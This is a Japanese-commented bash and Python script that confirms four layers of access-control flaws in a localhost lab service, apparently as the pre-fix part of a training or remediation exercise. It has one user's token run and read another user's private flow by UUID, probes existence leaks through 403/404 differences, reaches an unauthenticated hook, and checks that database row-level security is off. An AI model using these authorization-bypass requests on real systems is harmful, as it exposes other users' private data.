#!/usr/bin/env bash
# 修正前の構成で、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 送る要求は、シードに入っている架空のフローを1件ずつ指定したものだけ（総当たりや列挙はしない）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-48000}"
BASE_URL="http://127.0.0.1:${PORT}"
export BASE_URL

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-flow-owner-lab" and d.get("seed")=="flow-owner-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-flow-owner-lab did not become ready on ${BASE_URL} (not started, or another service on this port?)" >&2
  exit 1
fi
echo "  ready"

python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
TOKEN_A = "tok_user_a"
B_FLOW = "0c3a9ba2-b20f-42ca-a591-60b5162dbc37"      # 利用者B の非公開フロー
B_NAME = "private-echo-b"
NO_FLOW = "603f1b1c-99cb-420d-a8f5-9aef4023fbac"     # 存在しない ID
B_MARKER = "DEMO-B-5521"


def call(method, path, token=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode("utf-8")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8")
    except (urllib.error.URLError, OSError) as e:
        sys.exit(f"ERROR: request to {path} failed: {e}")


def fail(msg):
    sys.exit(f"FAIL: {msg}")


body = {"input": "lab-check"}

print("=== [1] Layer 1: the shared lookup ignores the owner when a flow is given by UUID ===")
for label, path, payload in (
    ("POST /api/respond", "/api/respond", {"flow": B_FLOW, **body}),
    ("POST /api/jobs/{flow_ref}", f"/api/jobs/{B_FLOW}", body),
):
    st, text = call("POST", path, TOKEN_A, payload)
    if st != 200 or B_MARKER not in text:
        fail(f"expected user A to run user B's flow through {label}, got HTTP {st} {text[:200]}")
    print(f"REPRODUCED Layer 1: user A ran user B's private flow through {label} (HTTP {st}, output contains {B_MARKER})")

print("=== [2] Layer 2: /api/run* leaves an existence difference and a raw 500 ===")
for path in ("/api/run", "/api/run/session", "/api/run/advanced"):
    st_other, text_other = call("POST", f"{path}/{B_FLOW}", TOKEN_A, body)
    st_none, text_none = call("POST", f"{path}/{NO_FLOW}", TOKEN_A, body)
    if st_other != 403 or st_none != 404 or text_other == text_none:
        fail(f"expected 403 for user B's flow and 404 for a missing flow on {path}, got {st_other} / {st_none}")
    print(f"REPRODUCED Layer 2: {path}: user B's flow -> HTTP {st_other}, missing flow -> HTTP {st_none} (existence is distinguishable)")
st, _ = call("POST", f"/api/run/{B_NAME}?user_id=foo", TOKEN_A, body)
if st != 500:
    fail(f"expected HTTP 500 for a malformed user_id, got {st}")
print("REPRODUCED Layer 2: a malformed ?user_id=foo reaches the lookup and ends in HTTP 500")

print("=== [3] Layer 3: lookups without an owner remain on routes that should not use them ===")
st, text = call("GET", f"/api/preview/{B_FLOW}", TOKEN_A)
if st != 200 or B_MARKER not in text:
    fail(f"expected user A to read user B's flow through the preview, got HTTP {st} {text[:200]}")
print(f"REPRODUCED Layer 3: user A read user B's private flow through GET /api/preview (HTTP {st})")
st, text = call("POST", f"/api/hooks/{B_FLOW}", None, body)
if st != 200 or B_MARKER not in text:
    fail(f"expected the public hook to run a flow with hook_enabled=false, got HTTP {st} {text[:200]}")
print(f"REPRODUCED Layer 3: the public hook ran a flow that is not enabled for hooks, without login (HTTP {st})")
PY

echo "=== [4] Layer 4: the DB returns every flow to a query without an owner ==="
state="$(docker compose exec -T db psql -U postgres -d lab_flows -t -A -c "SELECT relrowsecurity::text || ',' || pg_get_userbyid(relowner) FROM pg_class WHERE oid = 'public.flows'::regclass;")"
if [[ "$state" != "false,flow_app" ]]; then
  echo "FAIL: expected flows to be owned by flow_app without row-level security, got '${state}'" >&2
  exit 1
fi
raw_read="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); r=c.execute("SELECT count(*) FROM flows WHERE NOT hook_enabled").fetchone(); print(r[0])')"
if [[ "$raw_read" != "2" ]]; then
  echo "FAIL: expected the app role to read both private flows without any owner condition, got '${raw_read}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: flows owner=flow_app, row-level security=off, a query without an owner returned the private flows of both users"
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
